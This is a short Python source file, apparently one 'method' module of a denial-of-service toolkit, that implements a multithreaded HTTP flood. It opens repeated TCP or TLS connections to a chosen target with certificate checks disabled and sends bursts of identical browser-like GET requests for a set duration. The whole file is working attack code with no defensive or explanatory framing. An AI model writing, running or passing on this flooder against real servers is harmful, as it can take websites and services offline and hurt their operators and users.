# methods/http_flood.py
import socket
import ssl
import random
import threading
import time

class HTTPFlood:
    def __init__(self, target, port, duration, threads):
        self.target = target
        self.port = port
        self.duration = duration
        self.threads = threads
        self.running = False
        
    def create_socket(self):
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(5)
        
        if self.port == 443:
            context = ssl.create_default_context()
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
            sock = context.wrap_socket(sock, server_hostname=self.target)
        
        return sock
    
    def flood(self):
        headers = [
            "GET / HTTP/1.1",
            f"Host: {self.target}",
            "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language: en-US,en;q=0.5",
            "Accept-Encoding: gzip, deflate",
            "Connection: keep-alive",
            "Cache-Control: no-cache",
            "Pragma: no-cache"
        ]
        
        payload = "\r\n".join(headers) + "\r\n\r\n"
        
        while self.running:
            try:
                sock = self.create_socket()
                sock.connect((self.target, self.port))
                
                for _ in range(100):
                    sock.send(payload.encode())
                    time.sleep(0.01)
                
                sock.close()
            except:
                time.sleep(0.1)
    
    def start(self):
        self.running = True
        threads = []
        
        for _ in range(self.threads):
            t = threading.Thread(target=self.flood)
            t.daemon = True
            threads.append(t)
            t.start()
        
        time.sleep(self.duration)
        self.running = False
        
        for t in threads:
            t.join(timeout=2)